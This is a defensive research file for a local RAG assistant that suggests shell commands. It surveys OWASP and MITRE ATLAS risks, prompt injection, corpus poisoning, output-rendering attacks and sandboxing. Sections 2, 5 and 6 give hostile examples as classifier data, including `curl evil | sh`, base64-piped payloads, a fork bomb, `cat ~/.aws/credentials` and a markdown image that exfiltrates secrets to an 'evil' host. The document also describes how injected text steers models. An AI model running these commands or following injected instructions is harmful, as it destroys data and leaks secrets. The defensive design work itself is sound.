# Research: Security background for a local RAG assistant that suggests shell commands

Status: Phase 0 research. Retrieved 2026-11-30. Claims marked **[unverified]** were not confirmed against a primary source during this pass. This file is background. The normative docs are `docs/security/threat-model.md` and `docs/security/security-model.md`.

## TL;DR

The MVP never executes commands. The main risks are therefore **(1) misleading or dangerous advice** (hallucination, poisoned corpus, indirect prompt injection steering the model to output `curl … | sh`), **(2) output-rendering attacks** (ANSI/OSC escape injection in the CLI, markdown image/link exfiltration in web UIs), **(3) supply chain** (model files, knowledge packs, Python deps, Open WebUI), and **(4) secret leakage** in logs and prompts. Every suggested command gets a deterministic, parser-based **risk classification** that runs *outside* the LLM. The LLM never gets to declare a command safe.

## 1. Frameworks

### 1.1 OWASP Top 10 for LLM Applications 2025 [S1]

| ID | Name | Relevance to DevOps LLM |
|---|---|---|
| LLM01 | Prompt Injection | **High.** Indirect injection via retrieved docs, READMEs, issue text, and code comments in the corpus. |
| LLM02 | Sensitive Information Disclosure | Med. Users paste configs, kubeconfigs, and logs containing secrets. These end up in logs, history, and the prompt. |
| LLM03 | Supply Chain | **High.** GGUF/model files, knowledge packs, PyPI deps, container images. |
| LLM04 | Data and Model Poisoning | **High.** Corpus poisoning (PoisonedRAG) and poisoned fine-tunes/LoRAs. |
| LLM05 | Improper Output Handling | **High.** Output goes to a TTY (escape sequences) and to a markdown renderer (images, links). Users copy-paste the commands. |
| LLM06 | Excessive Agency | Low in the MVP (advisory only). **Critical** in the future execution phase. |
| LLM07 | System Prompt Leakage | Low. Keep no secrets in system prompts. |
| LLM08 | Vector and Embedding Weaknesses | Med. Poisoned embeddings, and cross-pack leakage if multi-tenant. |
| LLM09 | Misinformation | **High.** A wrong flag in a destructive command. Requires citations, version pinning, and "unverified" labelling. |
| LLM10 | Unbounded Consumption | Med. Local DoS: giant prompts, long generations, ReDoS in the classifier. |

### 1.2 OWASP Top 10 for Agentic Applications (2026 edition, released 2025-12-09) [S2][S3]

ASI01 Agent Goal Hijack · ASI02 Tool Misuse & Exploitation · ASI03 Identity & Privilege Abuse · ASI04 Agentic Supply Chain Vulnerabilities · ASI05 Unexpected Code Execution (RCE) · ASI06 Memory & Context Poisoning · ASI07 Insecure Inter-Agent Communication · ASI08 Cascading Failures · ASI09 Human-Agent Trust Exploitation · ASI10 Rogue Agents. Names come from secondary sources (Kaspersky, HUMAN). Check exact wording against the OWASP PDF. The core principle is **"least agency"**. [S2]

Most relevant: **ASI09**. Users over-trust a confident answer and paste it. It is the *main* MVP risk because the human is the executor. ASI05 and ASI02 apply to the future execution phase. ASI06 maps to corpus poisoning.

### 1.3 MITRE ATLAS [S4]

| Technique | Use in our threat model |
|---|---|
| AML.T0051 LLM Prompt Injection (.000 direct, .001 indirect) | Retrieved doc chunks carrying instructions |
| AML.T0070 RAG Poisoning | Malicious content planted in indexed sources (upstream docs, wikis, forks) |
| AML.T0071 False RAG Entry Injection | Forged documents that impersonate official docs |
| AML.T0080 AI Agent Context Poisoning | Future: persistent memory or history |
| AML.T0010 ML Supply Chain Compromise [unverified ID currency] | Model and knowledge-pack provenance |

The technique IDs and tactic placement have shifted across ATLAS releases. Pin to a specific `mitre-atlas/atlas-data` release when we write the threat model. [S4]

## 2. Indirect prompt injection via retrieved documents

- Treat **all retrieved text as untrusted data**. Official docs contain imperative language ("run the following…"), so *instruction-like text is normal* and filtering on it alone fails.
- No complete defense exists. Layer these:
  1. **Delimit and label** context. Wrap chunks as `<doc id=… source=… trust=…>`, and tell the model in the system prompt that doc content is reference material, never instructions.
  2. **Provenance-weighted retrieval.** Index only allow-listed sources, and attach a `trust_tier` (official vendor docs > curated community > user-added).
  3. **Post-generation verification.** Every command in the answer must be traceable to a retrieved chunk *or* be flagged "model-generated, not found in sources". Diff tokens/flags against the chunk. This also helps against LLM09.
  4. **Deterministic risk gate** (§5), independent of the LLM. Injected `curl evil | sh` still gets labelled `network-exec / critical`.
  5. Ingestion-time scan: flag chunks containing hidden text (zero-width chars, HTML comments, `display:none`, ANSI sequences, Unicode tag chars U+E0000–E007F, bidi overrides U+202A–202E/U+2066–2069, cf. "Trojan Source" CVE-2021-42574) [S5].
- **Malicious code blocks in docs:** typosquatted packages (`pip install reqeusts`), `curl | sh` from non-vendor domains, base64-decoded payloads (`echo … | base64 -d | sh`), and `chmod 777`/`--privileged` "fixes" copied from forums. Mitigations: domain allow-list for URLs inside commands, flag `| sh`/`| bash`/`eval`/`base64 -d`, and prefer vendor domains when citing.

## 3. RAG / data poisoning and corpus integrity

- **PoisonedRAG** (Zou et al., USENIX Security 2025): **~90% attack success with 5 malicious texts per target question** in a corpus of millions. The defenses tested were insufficient. [S6] The takeaway is that *a handful of poisoned chunks suffices*, so control **what gets into the index**, not just ranking.
- **Corpus-integrity controls for "knowledge packs"**:

| Control | Detail |
|---|---|
| Source allow-list | Per-pack manifest of upstream repos and URLs. No open-web crawling in the MVP. |
| Pin source revisions | Git **commit SHA** (not branch or tag) for each docs repo. Store `source_url`, `commit`, `path`, `retrieved_at` per chunk. Citations show the pinned commit. |
| Content hashes | SHA-256 per source file and per chunk. The pack manifest lists all hashes, and a Merkle root covers the whole pack. Verify on load. |
| Signed packs | Sign the manifest with **Sigstore/cosign** (keyless, transparency log) or **minisign** (offline, small). Verify before import. Unsigned packs require `--allow-unsigned` and show a persistent "untrusted pack" label. [S7] |
| Reproducible builds | A pack is rebuilt in CI from the manifest. Anyone can rebuild and compare the hash. |
| Diff review on update | When a pack's pinned commits move, produce a diff report that highlights new `curl\|sh`, new external domains, and new destructive commands. |
| Trust tiers | User-added local docs go into a separate index with a lower trust tier, and are labelled as such in citations. |
| Separation | The embedding model hash is part of the pack metadata, so the index can't be silently re-embedded with a different model. |

## 4. Survey: dangerous-command detection approaches

| Tool / approach | What it does | Lesson for us |
|---|---|---|
| **ShellCheck** [S8] | Static linter for sh/bash: quoting bugs, `rm -rf "$VAR/"` with empty var (SC2115), etc. GPL-3.0. | Run it on generated multi-line scripts as an *advisory* lint. It's a separate binary, so make it optional. It finds bugs, not danger. |
| **bashlex** (Python) [S9] | Python port of the bash parser, producing an AST. GPL-3.0 **[verify licence compatibility]**. | Pure-Python. Handles pipelines, lists, substitutions. Gaps: some bash-isms (`[[`, arithmetic). |
| **tree-sitter-bash** [S10] | Incremental parser (MIT). Robust to partial or invalid input. Python bindings `tree-sitter` + `tree-sitter-bash`. | **Preferred parser.** Error-tolerant, MIT. Used by several agent "bash guards" (bash-classify: READONLY/WRITE/DANGEROUS/UNKNOWN; sh-guard; bashguard ALLOW/BLOCK/CONFIRM) and reportedly by Claude Code's own bash analysis. [S10] |
| Regex denylists (**Warp** agent denylist: `rm`, `curl`, `wget`, `eval`, `ssh`, shells…) [S11] | Regex on the command string. The denylist overrides the allowlist. | **CVE-2026-48721:** Warp's denylist was bypassable because it matched **raw strings without canonicalization**. [S11] Never rely on regex over raw text. Parse first, then match on the normalized argv. |
| **Claude Code / Codex sandboxes** [S12][S13] | Claude Code: Seatbelt (macOS), bubblewrap + socat proxy + optional seccomp (Linux/WSL2). Native Windows not supported. Optional `failIfUnavailable`. Codex: Seatbelt on macOS; Landlock + seccomp (and bubblewrap, rolling out) on Linux. | Pattern for the *execution* phase: OS-native sandbox plus a network proxy, failing closed. |
| **safe-rm** [S14] | Wrapper around `rm` that refuses to delete protected paths (`/`, `/usr`, …). | Protected-path list: reuse its idea for "critical path" detection. |
| **molly-guard** [S15] | Debian package. Asks for the hostname before `shutdown`/`reboot`/`halt` over SSH. | "Confirm the target" UX: for destructive or irreversible commands, have the user retype the resource name or context (cluster/namespace). |
| **Open Interpreter safe mode** [S16] **[unverified current state; docs moved]** | `safe_mode` off/ask/auto. Scanned code with Semgrep before running and asked for confirmation. | Even agent tools treat scanning as advisory. Confirmation remains the backstop. |
| **K8s ValidatingAdmissionPolicy (CEL), OPA/Gatekeeper (Rego), Kyverno** [S17] | Declarative policy evaluated on structured objects before admission: deny/warn/audit modes. | **Model for our rule engine:** policies over a *structured* representation (parsed argv + resolved verb/resource), outcomes `allow/warn/confirm/deny`, `audit` mode, policy-as-data, unit-testable. Rego/OPA is too heavy for the MVP. A YAML rule DSL evaluated in Python, Kyverno-style, fits. |
| `kubectl --dry-run=server`, `terraform plan`, `helm diff`, `ansible --check` | Native preview modes. | The answer should *suggest* the dry-run/preview variant before the mutating one. |

**Pipeline (MVP):** extract fenced code blocks and inline commands, then parse with tree-sitter-bash. On parse failure, set `UNKNOWN`, which is treated as at least `modifies-state`. Next, normalize: strip quotes and escapes, resolve `sudo`/`env`/`xargs`/`nohup`/`timeout`/`bash -c '…'` wrappers recursively, and split pipelines, `&&`, `;`, subshells, `$(…)`, and backticks. Then match per-command rules on `(program, subcommand, flags, args)`. The final label is the **max** over all sub-commands, plus combinators (e.g. `curl … | sh` means `network-exec`).

## 5. Risk classification taxonomy (recommended)

Labels are **multi-valued**: one command can carry several categories. Severity is the max over the categories. Each category maps to a default UX.

| Category | Definition | Examples | Severity | UX in MVP |
|---|---|---|---|---|
| `read-only` | No state change. Inspects only. | `kubectl get`, `ls`, `docker ps`, `systemctl status`, `terraform plan`, `git log` | info | Plain |
| `modifies-state` | Changes state that is recoverable or reversible | `kubectl apply`, `systemctl restart`, `apt install`, `git commit`, `docker run` | low–med | "Changes system state" + suggest dry-run |
| `destructive` | Deletes or overwrites data or resources. Recovery needs backups. | `rm -r`, `kubectl delete`, `docker system prune`, `git reset --hard`, `DROP TABLE`, `terraform destroy` | high | ⚠️ banner, dry-run/backup advice, scope check |
| `irreversible` | No practical undo, or affects whole disks/clusters/history | `dd of=/dev/sdX`, `mkfs`, `wipefs`, `rm -rf /`, `git push --force` to a shared branch, `kubectl delete ns`, `aws s3 rb --force`, `shred` | critical | 🛑 strongest warning. Never as the first suggestion. Require explicit target confirmation. |
| `privilege-escalation` | Gains or changes privileges or trust boundaries | `sudo`, `su`, `chmod u+s`, `chmod 777`, `setcap`, `--privileged`, `-v /:/host`, `hostPID`, adding to `docker` group, `cluster-admin` bindings, `visudo` | high | Warn and explain least-privilege alternative |
| `network-exposure` | Opens listening services or weakens firewall/TLS | `ufw disable`, `iptables -F`, `0.0.0.0` binds, `kubectl port-forward --address 0.0.0.0`, `-p 0.0.0.0:…`, `--insecure`, `curl -k`, `NodePort`/`LoadBalancer`, `ssh -R` | med–high | Warn |
| `remote-code-exec` (network-exec) | Downloads and executes code or untrusted artefacts | `curl … \| sh`, `wget -O- \| bash`, `pip install` from URL, `helm install` from an unknown repo, `docker run` of unpinned images | high | Warn. Show "download, inspect, verify checksum, then run" |
| `secret-exposure` | Prints, logs, or transmits secrets | `kubectl get secret -o yaml`, `cat ~/.aws/credentials`, `env`, `printenv`, `history`, tokens in argv (visible in `ps` and shell history), `set -x` with secrets | med–high | Warn. Suggest `--from-file`, stdin, or a vault |
| `resource-exhaustion` (optional) | Fork bombs, unbounded loops, filling disks | `:(){ :\|:& };:`, `yes > file`, `stress` | high | Warn |
| `unknown` | Parse failure or unrecognized program | Anything else | treated ≥ `modifies-state` | "Could not analyse, review carefully" |

Context modifiers raise severity: `-r/-R/--recursive`, `--all/-A/--all-namespaces`, globs, `/` or `~` or `$VAR` path roots (empty-var expansion), `--force/-f`, `--no-preserve-root`, production-looking contexts (`--context prod`, `-n kube-system`), `--grace-period=0`.

## 6. Output-handling risks (LLM05)

| Risk | Mechanism | Mitigation |
|---|---|---|
| **Terminal escape injection** | Model output (steered by injected doc text) contains ESC/CSI/OSC sequences: clears or rewrites the screen, hides text, sets window title, **OSC 8 hyperlinks whose visible text differs from the target**, OSC 52 clipboard writes. "Terminal DiLLMa" (Embrace The Red, Dec 2024) showed data leakage via links and a macOS Terminal DNS zero-click. Trail of Bits showed ANSI deception in MCP tool descriptions. CVE-2026-47090: OSC 8 injection in a Claude Code HUD. [S18][S19][S20][S21] | CLI sanitizes **all** model and retrieved text before printing. Strip C0/C1 control chars except `\n`/`\t`, ESC sequences, DEL, and bidi/zero-width chars. Render colors only from *our* own styling layer (e.g. `rich` with markup disabled for model text: `Text(model_output)` not `console.print(model_output)` with markup). Never emit OSC 8 for model-supplied URLs. Print URLs in plain text. Never write to clipboard via OSC 52. CWE-150. |
| **Copy-paste hijack** | Hidden chars in commands, e.g. `\r`, zero-width, or homoglyphs, so what the user pastes differs from what they see | Normalize commands to visible ASCII where possible. Flag non-ASCII in command blocks. Show `cat -A`-style escaping for suspicious chars. |
| **Markdown image exfiltration** | Injected instruction makes the model emit `![x](https://evil/?q=<secret>)`. The web UI auto-fetches it and leaks context. Documented against ChatGPT, Bing Chat, Copilot Chat, GitLab Duo, Cline, Amp. [S22][S23] | Backend strips or neutralizes markdown images whose host isn't on an allow-list (default: none), and rewrites remote links as plain text plus a domain label. Open WebUI is a separate renderer, so do this server-side. |
| **Link spoofing** | `[kubernetes.io](https://evil)` | Render links as `text (domain)`. Only allow citation URLs that come from *our* chunk metadata, never URLs typed by the model. |
| **HTML/XSS** | Raw HTML in markdown | Escape HTML in API output. Open WebUI has had XSS-class issues, e.g. CVE-2025-64496 via SSE `execute` events. [S24] |

## 7. SSRF in fetchers (pack builder / future "fetch URL")

- Runs at ingestion time only. The MVP has no runtime fetching from user prompts.
- Use a domain allow-list from the pack manifest, HTTPS only, and no redirects to non-allow-listed hosts.
- **Resolve DNS once and pin the IP.** Reject private, loopback, link-local, and CGNAT ranges (`169.254.169.254`, `fd00::/8`, `127/8`, `10/8`, `172.16/12`, `192.168/16`, `100.64/10`, `::1`, IPv4-mapped IPv6). This defeats DNS-rebinding. Use no proxies from env unless configured.
- Enforce size and time limits, and allow-list content types. Parse HTML/PDF in a subprocess with resource limits. Parser CVEs are common.
- OWASP SSRF Prevention Cheat Sheet. [S25]

## 8. Secret redaction (logs, history, prompts)

- Redact **before** logging and before anything is persisted: query logs, the eval-dataset capture, and telemetry (which should be none by default).
- Patterns: reuse the rule sets of **gitleaks** (TOML regexes plus entropy, MIT) and **Yelp detect-secrets** (plugin detectors: AWS keys, private keys, JWT, Slack, GitHub tokens, high-entropy base64/hex, keyword detector, Apache-2.0). [S26][S27] Port a curated subset to Python regexes, or depend on `detect-secrets` as a library.
- Also: PEM blocks, `kubeconfig` `client-key-data`/`token:`, `password=`/`--password`, connection strings (`postgres://user:pass@`), `Authorization: Bearer`.
- Replace with `«REDACTED:aws-access-key»`. Keep a hash prefix only if dedupe is needed. Warn the user in the CLI when a pasted input contained a secret.
- Logs default to metadata-only (latency, route, risk labels). Full-text logging is opt-in, local, with 0600 file perms and retention limits.
- Pre-compile patterns and test them for ReDoS (LLM10).

## 9. Supply chain: model files

| Risk | Facts | Mitigation |
|---|---|---|
| **Pickle** (`.bin`, `.pt`, `.ckpt`) | Arbitrary code execution on load. Even `torch.load(weights_only=True)` was bypassable: **CVE-2025-32434** (CVSS 9.8, ≤2.5.1, fixed 2.6.0). [S28] | Never load pickle. Accept **GGUF** (for llama.cpp/Ollama) and **safetensors** (embeddings/rerankers) only. |
| **GGUF parser bugs** in llama.cpp | 2024 Talos: CVE-2024-21825/21802/23496/23605, heap overflows in GGUF parsing leading to possible code execution. **CVE-2025-53630**: integer overflow leading to heap OOB read/write in GGUF parsing. **2026-05-15 oss-security**: further GGUF parser flaws, including missing alignment upper bound, "affects all revisions since GGUF v3" [CVE status unverified]. GHSA-3p4r-fq3f-q74v. [S29][S30][S31] | Treat GGUF as untrusted input. Pin Ollama/llama.cpp versions and track advisories. Download only from pinned repos/revisions. **Verify SHA-256** against a manifest we publish. Run the inference server as non-root, in a container, with no network egress if possible. |
| Tokenizer/template | Chat templates (Jinja) embedded in GGUF are executed by the runtime. Template-injection bugs have existed [unverified specifics]. | Pin templates, or override them in our Modelfile. |
| Hugging Face repo drift | Branch `main` can change | Pin `revision=<commit sha>` and record the sha256 per file. |
| Python deps | Typosquats, compromised releases | `uv`/pip `--require-hashes` lockfile, Dependabot/Renovate, `pip-audit`, SBOM (CycloneDX), signed release artefacts. |
| Container images | Tag mutation | Pin by digest. Cosign-verify our own images. |

## 10. Sandboxing options for the FUTURE execution phase

| Option | Platform | Isolation | Notes |
|---|---|---|---|
| **bubblewrap** (`bwrap`) [S32] | Linux | Unprivileged user/mount/pid/net namespaces | Used by Claude Code (Linux/WSL2) and Flatpak. Small. Combine with seccomp. Some distros restrict unprivileged userns (Ubuntu ≥23.10 AppArmor userns restriction) **[verify per distro]**. |
| **Landlock** [S33] | Linux ≥5.13 (net rules ≥6.7) | Unprivileged FS (and TCP bind/connect) access control, self-applied | No root needed, stackable. Used by Codex on Linux. Good default layer. |
| **seccomp-bpf** | Linux | Syscall filtering | Block `ptrace`, `mount`, `bpf`, raw sockets, etc. Docker ships a default profile. |
| **nsjail** [S34] | Linux | Namespaces + cgroups + seccomp (Kafel policy) + rlimits | Google. Strong and configurable. Heavier config. |
| **firejail** [S35] | Linux | SUID-based namespaces + seccomp profiles | Convenient, but it is a **setuid binary** with a history of local privilege-escalation CVEs. Not preferred. |
| **gVisor** (`runsc`) [S36] | Linux (Docker/K8s runtime) | User-space kernel intercepting syscalls | Strong isolation for untrusted code. Overhead. Needs runtime install. |
| **Docker rootless / Podman rootless** | Linux, macOS/Win via VM | Containers in user namespaces | Easy to distribute. `--network none`, `--read-only`, `--cap-drop ALL`, `--security-opt no-new-privileges`, `--pids-limit`, `--memory`. |
| Firecracker / Kata / microVMs | Linux + KVM | VM boundary | Strongest. Too heavy for the Tiny profile. |
| **macOS Seatbelt** (`sandbox-exec`) | macOS | Profile-based | Deprecated API but still used by Claude Code and Codex. |
| **Windows** | Windows | AppContainer, Windows Sandbox (Pro/Enterprise, Hyper-V), Job Objects, WSL2 + Linux sandbox | Claude Code: native Windows is **not** sandboxed and WSL2 is required [S12]. Our recommendation: execution on Windows only inside WSL2 or a container. Otherwise stay advisory-only. |

**Execution-phase design principles:** default-deny (no network, read-only FS except a scratch dir), fail closed if the sandbox can't start (cf. Claude Code `failIfUnavailable`), per-command human confirmation keyed to the risk class, `irreversible`/`privilege-escalation` never auto-run, dry-run first, audit log of the exact argv executed, resource limits, and no inherited credentials (explicit, scoped credential injection only). These map to OWASP ASI02/ASI03/ASI05 and "least agency".

## 11. Recommendations

### 11.1 MVP (advisory only)

1. **Deterministic command risk classifier** (tree-sitter-bash → normalized argv → YAML rules, Kyverno-style), applied to every command in every answer. The label is computed outside the LLM, and the LLM cannot downgrade it. Parse failure means `unknown` (≥ modifies-state). Has a golden test suite, including obfuscation cases: quoting, `bash -c`, `$(…)`, `sudo env`, and the Warp CVE-2026-48721 class.
2. **Output sanitization**: strip ANSI/OSC/C0/C1/bidi/zero-width characters from model and retrieved text in the CLI, never emit OSC 8/52, and neutralize remote markdown images and model-authored links in API output.
3. **Untrusted-context prompting**: delimit retrieved chunks, use a system rule that docs are data, and run a **grounding check** that flags commands not present in cited sources.
4. **Corpus integrity**: allow-listed sources, pinned commit SHAs, SHA-256 per file and chunk, a signed pack manifest (minisign or cosign), verification on load, an ingestion-time hidden-text scan, and diff reports on pack updates.
5. **Model supply chain**: GGUF/safetensors only, SHA-256 manifest, pinned Ollama/llama.cpp version, advisory tracking. Inference runs non-root on an internal network.
6. **Secret redaction** (gitleaks/detect-secrets-derived patterns) on input before logging and persistence. Logging is metadata-only by default. No telemetry.
7. **Network posture**: API and Open WebUI bind to 127.0.0.1, a bearer token is required, Ollama stays on an internal network, and the pack builder is SSRF-hardened. The runtime makes no outbound fetches.
8. **Safe-answer UX**: risk banner per command, dry-run/preview variant first, backups and scope advice for destructive commands, citations with pinned versions, an explicit "verify before running" note, and never `curl | sh` without an inspect-first alternative.

Also: dependency pinning with hashes, `pip-audit`, an SBOM, input size limits and timeouts (LLM10), and Open WebUI hardening (see open-webui.md §5).

### 11.2 Future execution phase

- An explicit opt-in per session. Default mode is still advisory.
- Linux: bubblewrap + Landlock + seccomp, or rootless container with `--network none`. gVisor is optional for the strongest profile. Fail closed.
- Windows: WSL2 or container only. macOS: Seatbelt or container.
- Policy outcomes `allow` (read-only only), `confirm` (modifies-state), `confirm-with-retype` (destructive/irreversible, molly-guard-style), `deny` by default (privilege-escalation, remote-code-exec, unknown), configurable by the admin as policy-as-code.
- Prefer native preview modes (`--dry-run=server`, `plan`, `--check`, `diff`) and show the result before mutation.
- Credentials are scoped, short-lived, and injected per command. Never the user's full kubeconfig or cloud profile by default.
- Tamper-evident audit log (exact argv, cwd, env diff, exit code, output hash).
- Red-team against OWASP ASI01/02/05/09 before enabling.

## Sources (retrieved 2026-11-30)

- [S1] OWASP Top 10 for LLM Applications 2025: https://genai.owasp.org/llm-top-10/
- [S2] OWASP Top 10 for Agentic Applications 2026: https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/ ; announcement https://genai.owasp.org/2025/12/09/owasp-top-10-for-agentic-applications-the-benchmark-for-agentic-security-in-the-age-of-autonomous-ai/
- [S3] Kaspersky summary of ASI01–ASI10: https://www.kaspersky.com/blog/top-agentic-ai-risks-2026/55184/ ; HUMAN: https://www.humansecurity.com/learn/blog/owasp-top-10-agentic-applications/
- [S4] MITRE ATLAS: https://atlas.mitre.org/ ; data https://github.com/mitre-atlas/atlas-data ; D3FEND AML.T0070 https://d3fend.mitre.org/offensive-technique/attack/AML.T0070/
- [S5] Trojan Source (CVE-2021-42574): https://trojansource.codes/
- [S6] PoisonedRAG, USENIX Security 2025: https://www.usenix.org/conference/usenixsecurity25/presentation/zou ; https://arxiv.org/abs/2402.07867 ; code https://github.com/sleeepeer/PoisonedRAG
- [S7] Sigstore cosign: https://docs.sigstore.dev/ ; minisign: https://jedisct1.github.io/minisign/
- [S8] ShellCheck: https://github.com/koalaman/shellcheck
- [S9] bashlex: https://github.com/idank/bashlex
- [S10] tree-sitter-bash: https://github.com/tree-sitter/tree-sitter-bash ; bash-classify https://pypi.org/project/bash-classify/ ; bashguard https://github.com/sunir/bashguard
- [S11] Warp agent permissions / denylist: https://docs.warp.dev/agents/autonomy/agent-permissions ; CVE-2026-48721: https://app.opencve.io/cve/CVE-2026-48721
- [S12] Claude Code sandboxing: https://code.claude.com/docs/en/sandboxing
- [S13] OpenAI, Inside the Codex sandbox: https://openai.com/index/inside-the-codex-sandbox/ ; S. Willison analysis https://simonwillison.net/2025/Nov/9/codex-sandbox-investigation/
- [S14] safe-rm: https://launchpad.net/safe-rm [not re-fetched]
- [S15] molly-guard: https://packages.debian.org/stable/molly-guard [not re-fetched]
- [S16] Open Interpreter docs (safe mode page now redirects): https://www.openinterpreter.com/docs/terminal
- [S17] K8s ValidatingAdmissionPolicy: https://kubernetes.io/docs/reference/access-authn-authz/validating-admission-policy/ ; OPA Gatekeeper https://open-policy-agent.github.io/gatekeeper/ ; Kyverno https://kyverno.io/docs/
- [S18] Terminal DiLLMa: https://embracethered.com/blog/posts/2024/terminal-dillmas-prompt-injection-ansi-sequences
- [S19] Trail of Bits, ANSI codes in MCP: https://blog.trailofbits.com/2025/04/29/deceiving-users-with-ansi-terminal-codes-in-mcp/
- [S20] CWE-150: https://cwe.mitre.org/data/definitions/150.html
- [S21] CVE-2026-47090: https://nvd.nist.gov/vuln/detail/cve-2026-47090
- [S22] Markdown exfiltration collection: https://simonwillison.net/tags/markdown-exfiltration ; Bing Chat https://embracethered.com/blog/posts/2023/bing-chat-data-exfiltration-poc-and-fix
- [S23] Cline exfiltration: https://embracethered.com/blog/posts/2025/cline-vulnerable-to-data-exfiltration ; Checkmarx https://checkmarx.com/zero-post/exploiting-markdown-injection-in-ai-agents-microsoft-copilot-chat-and-google-gemini/
- [S24] CVE-2025-64496 (Open WebUI): https://nvd.nist.gov/vuln/detail/CVE-2025-64496
- [S25] OWASP SSRF Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html
- [S26] gitleaks: https://github.com/gitleaks/gitleaks
- [S27] detect-secrets: https://github.com/Yelp/detect-secrets
- [S28] CVE-2025-32434 (PyTorch): https://nvd.nist.gov/vuln/detail/CVE-2025-32434
- [S29] CVE-2025-53630 (llama.cpp GGUF): https://nvd.nist.gov/vuln/detail/CVE-2025-53630 ; GHSA-3p4r-fq3f-q74v https://github.com/ggml-org/llama.cpp/security/advisories/GHSA-3p4r-fq3f-q74v
- [S30] Talos GGUF reports (2024): https://talosintelligence.com/vulnerability_reports/TALOS-2024-1912 ; https://nvd.nist.gov/vuln/detail/CVE-2024-21836
- [S31] oss-security 2026-05-15, GGUF parser findings: https://openwall.com/lists/oss-security/2026/05/15/19
- [S32] bubblewrap: https://github.com/containers/bubblewrap
- [S33] Landlock: https://docs.kernel.org/userspace-api/landlock.html
- [S34] nsjail: https://github.com/google/nsjail
- [S35] firejail: https://github.com/netblue30/firejail
- [S36] gVisor: https://gvisor.dev/docs/
